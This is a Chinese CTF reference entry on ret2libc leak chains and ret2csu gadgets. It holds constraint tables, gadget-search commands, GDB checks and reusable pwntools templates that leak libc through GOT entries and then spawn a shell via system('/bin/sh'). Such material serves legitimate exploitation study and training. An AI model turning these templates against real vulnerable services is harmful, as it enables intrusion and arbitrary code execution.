---
id: stack-ret2libc-and-ret2csu
title: "ret2plt/ret2libc 泄露链与 ret2csu 通用调用 Gadget"
category: 02-Pwn
subcategory: stack
summary: "从 PLT/GOT 泄露 libc 到 ret2libc，并给出 ret2csu 的约束与调用模板。"
glibc_versions: ["any (ret2csu availability depends on link-time CRT)"]
arch: [amd64, i386]
platform: [linux]
primitives: [stack-overflow, arbitrary-read]
provides: [libc-leak, code-execution]
mitigations_bypass: [nx, pie, aslr, full-relro-read]
reliability: medium
verified_on: []
tags: [ret2libc, ret2plt, ret2csu, plt, got, libc-database, __libc_csu_init, pop-rdi]
sources:
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/common-binary-protections-and-bypasses/aslr/ret2plt.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/rop-return-oriented-programing/ret2csu.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/rop-return-oriented-programing/ret2lib/README.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/attack-playbook.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

该路线适用于动态链接的 Linux ELF：存在栈溢出或可控返回地址，能调用已导入的 PLT 函数，并且至少有一个可读的 GOT 项。目标通常是先泄露 libc 地址，再第二次调用 `system`/`execve`，或用 ret2csu 设置普通 gadget 不存在的寄存器。

| 阶段 | 需要的事实 | 核验方法 / 关键条件 |
|---|---|---|
| PLT 调用 | `foo@plt` 地址、参数寄存器可控 | `objdump -d -j .plt`；i386 参数在栈，amd64 用 rdi/rsi/rdx |
| GOT 泄露 | 目标符号 GOT 槽位于可读页 | `readelf -r ./vuln`；Full RELRO 只阻止写 GOT，不阻止读 GOT |
| 延迟绑定 | 槽中是 libc 地址而非 PLT+6 | 调用前该函数已执行过，或正通过 `foo@plt` 调用本身来触发解析 |
| 回链重入 | `main`/漏洞函数再次可达 | 第二阶段的 PIE/libc 基址必须沿用同一进程实例 |
| ret2csu | 二进制含 `__libc_csu_init` 的 pop/call 序列 | `readelf -Ws` 找不到不代表被 strip 的二进制没有；必须搜指令特征 |
| libc 对齐 | 泄露地址减符号偏移得页对齐基址 | 多个符号反推的 base 必须一致，base 末 12 位为 0 |

```bash
checksec --file=./vuln
objdump -d -M intel ./vuln | sed -n '/<__libc_csu_init>/,/^$/p'
ROPgadget --binary ./vuln --depth 20 | grep -E 'pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret'
ROPgadget --binary ./vuln | grep -E 'pop rdi ; ret|pop rsi ; ret|pop rdx ; ret'
```

关键版本差异：`__libc_csu_init` 是**链接时 CRT 产物**。glibc 2.34 的启动代码重构让多数新链接的二进制不再包含传参给 `__libc_csu_init` 的旧式序列，因此很多新工具链产物没有经典 ret2csu；但旧 CRT 链接、后来运行在新 libc 上的二进制仍可能保留该 gadget。判断依据只能是目标 ELF 的真实反汇编，不能只看运行环境 libc 版本。

经典两段式（不同编译器/链接器可能交换寄存器角色）：

```asm
; 第一段：从栈上装载 6 个值
pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret

; 第二段：把值搬入调用约定寄存器，再从内存槽取函数地址调用
mov rdx, r15
mov rsi, r14
mov edi, r13d        ; 仅写低 32 位并零扩展，不能传任意 64 位 rdi
call qword ptr [r12 + rbx*8]
add rbx, 1
cmp rbp, rbx
jne .loop
add rsp, 8           ; 该槽是否存在由实际反汇编确认
pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15
ret
```

| 角色 | 常见布局 A | 常见布局 B（需实测） | 约束 |
|---|---|---|---|
| 间接调用槽 | `[r12 + rbx*8]` | `[r15 + rbx*8]` | 这里放的是**存放函数指针的内存地址**，不是函数首地址 |
| 第 1 参数 | `edi = r13d` | `edi = r12d` | 零扩展；fd/小整数可用，高地址指针不适合 |
| 第 2 参数 | `rsi = r14` | `rsi = r13` | 64 位 |
| 第 3 参数 | `rdx = r15` | `rdx = r14` | 64 位 |
| 循环控制 | `rbx=0, rbp=1`（单次调用） | 同左 | 调用返回后 `rbx+1 == rbp` 才退出循环 |

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

**泄露链**：先确认 `puts@plt`/`write@plt`/`printf@plt` 或其他输出函数存在。调用 `puts@plt(puts@got)` 最简洁，但 `puts` 遇 NUL 停止，amd64 远地址通常只稳定泄露低 6 字节，解析时补两个 NUL 并用 `assert(base & 0xfff == 0)` 校验。`write@plt(1, got, 8)` 按长度输出，更干净，但需要同时控制 rdi/rsi/rdx；没有三个 pop 时可用 ret2csu 或 `write` 的现成调用序列。泄露后返回 `main`/已知重入点，第二阶段在**同一连接、同一进程**中发送 `system("/bin/sh")` 或 ORW 链。Full RELRO 下 GOT 已全部解析且不可写，仍是有效泄露源；不要把 GOT 当代码地址 `ret` 过去。

**未知 libc**：至少泄露两个已解析符号（例如 `puts` 与 `read`），并保留完整地址值；用本地 `libc-database` 的 `find`/pwntools `search_by_symbol_offsets()` 匹配候选。候选必须让所有泄露地址减各自符号偏移得到**同一个页对齐基址**；单个符号可能匹配多个 libc。不要用本机 `elf.libc` 推断远程 libc，除非版本已由题目附件或泄露的 Build ID 确认。使用 `one_gadget` 时必须逐条满足其寄存器和 `[rsp+...]` 约束，否则优先 `system("/bin/sh")`。

**ret2csu 调用约定**：

- 单次调用设 `rbx=0`、`rbp=1`，让 `call [r12]` 只命中一个槽；返回后循环条件立刻成立。如果想复用循环连续调用函数表，要理解循环期间参数源寄存器不会从栈上重载，所有调用会拿到同一组参数。
- `call qword ptr [r12+rbx*8]` 是**二级解引用**：`r12+rbx*8` 必须指向一个 8 字节内存槽，槽中才是可执行地址。优先选已解析的 GOT 槽（例如已调用过的 `read`）作为槽，或把 `foo@plt` 的地址预先写到 BSS 并让槽指向该 BSS 地址。若槽中还是未解析的 PLT+6 桩，间接调用是否成功取决于解析器对栈布局的假设，应在 GDB 中验证，不要默认成立。
- 被调用函数必须能正常 `ret` 回到第二段内部 `call` 的下一条指令，并保持 callee-saved 寄存器。函数若用 `exit`/`longjmp` 结束、或破坏 rbx/rbp/r12-r15，会破坏循环出口。
- 返回栈布局：第二段 `call` 的返回地址由硬件消耗；从循环退出到最终 `ret` 之间，通常还要消耗 `add rsp,8` 的一个槽和 6 个 pop 槽。即紧接 `CSU_CALL` 后准备 `PAD8 + rbx + rbp + r12 + r13 + r14 + r15` 共 7 个 qword，再放下一段 RIP；若实际反汇编没有 `add rsp,8`，少放一个并重测。
- 若 `pop rdi; ret` 可用，不需要为了“通用”强行用 ret2csu；ret2csu 主要用于缺少 rdx/rsi 等 gadget 的二进制。ret2csu 同样受 `movaps` 的 16 字节对齐约束，可在最终 `system` 前加 `ret` 修正。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

先泄露 libc，再重入：

```python
from pwn import *
context.binary = elf = ELF("./vuln", checksec=False)
libc = ELF("./libc.so.6", checksec=False)   # 仅在版本已确认时这样写
io = process("./vuln")
OFF = 0x48                                   # 到 saved RIP 的字节数，用 cyclic 实测

pop_rdi = ROP(elf).find_gadget(["pop rdi", "ret"]).address
payload = flat(
    b"A" * OFF,
    pop_rdi, elf.got["puts"],
    elf.plt["puts"],
    elf.sym["main"],
)
io.sendline(payload)
leak = u64(io.recvline().rstrip(b"\n").ljust(8, b"\x00"))
libc.address = leak - libc.sym["puts"]
assert libc.address & 0xfff == 0, hex(libc.address)
log.success("libc base = %#x", libc.address)

binsh = next(libc.search(b"/bin/sh\x00"))
payload = flat(
    b"A" * OFF,
    pop_rdi, binsh,
    libc.sym["system"],
)
io.sendline(payload)
io.interactive()
```

用 ret2csu 调 `write(1, write@got, 8)` 的改参模板（`CSU_POP/CSU_CALL` 从目标反汇编复制，不能照抄下面的占位值）：

```python
CSU_POP  = 0x40123a   # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CSU_CALL = 0x401220   # mov rdx,r15; mov rsi,r14; mov edi,r13d; call [r12+rbx*8]; ...
CALL_SLOT = elf.got["write"]  # 确认槽中已是 write 代码地址；否则先写入 BSS 槽

csu = flat(
    CSU_POP,
    0, 1, CALL_SLOT, 1, elf.got["write"], 8,   # rbx,rbp,r12,r13,r14,r15
    CSU_CALL,
    0, 0, 0, 0, 0, 0, 0,                        # add rsp,8 的槽 + 六个 pop
    elf.sym["main"],                            # 下一段 RIP
)
io.sendline(b"A" * OFF + csu)
leaked = u64(io.recv(8))
log.info("write@libc = %#x", leaked)
```

若使用未知 libc，用两次泄露后离线匹配，而不是写死本机偏移：

```python
# 伪代码接口：leak_pair 需从同一进程分别泄露 puts 与 read 的 GOT 槽
from pwnlib.libcdb import search_by_symbol_offsets
leaks = {"puts": puts_leak, "read": read_leak}
path = search_by_symbol_offsets(leaks, unstrip=False)
libc = ELF(path, checksec=False)
bases = {name: addr - libc.sym[name] for name, addr in leaks.items()}
assert len(set(bases.values())) == 1
libc.address = next(iter(bases.values()))
assert libc.address & 0xfff == 0
```

GDB 验证 ret2csu 二级解引用与栈布局：

```gdb
b *CSU_CALL
c
x/gx $r12 + $rbx*8          # 必须是指针槽
x/i *(void **)($r12 + $rbx*8)
p/x $rdi
x/9gx $rsp                  # 预判 call 返回后的 epilogue 槽位
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| 泄露值不是 libc 地址，像 `0x...` 二进制地址 | 第一次调用该函数，GOT 仍是 PLT 桩；或读错 GOT 偏移 | 使用已执行的输出函数，或直接 `puts@plt(puts@got)`；用 `readelf -r` 核准 GOT 偏移 |
| `libc.address` 不平衡或低 12 位非 0 | 泄露解析少字节、填充方向错误、符号偏移与 libc 文件不匹配 | 用 `write` 泄露完整 8 字节；用 `ljust(8,b"\0")`；多泄露一个符号并核验所有基址一致，更换候选 libc |
| ret2csu 到 `call [r12]` 就崩 | 误把函数首地址放 r12，或槽中未解析/已被 RELRO 锁定为别的值 | r12 放“存放函数指针的槽地址”；GDB 执行 `x/gx` 确认槽中是可执行地址；改用已知已解析槽或 BSS 自建槽 |
| ret2csu 调用返回后进入死循环/再次 call | `rbp` 未设为 `rbx+1`；或 callee 改了 rbx；漏了 epilogue 槽位 | 单次调用 `rbx=0,rbp=1`；在 `cmp rbp,rbx` 断点看值；按反汇编补 `add rsp,8` 与六个 pop |
| `movaps` 异常或参数被截断 | 栈未按 ABI 对齐；`mov edi,r13d` 只能传 32 位，高地址指针被截断 | 在目标 libc 函数入口检查 `$rsp & 0xf`，必要时加 `ret`；高地址第一参数改用主 ELF 的 `pop rdi; ret` |
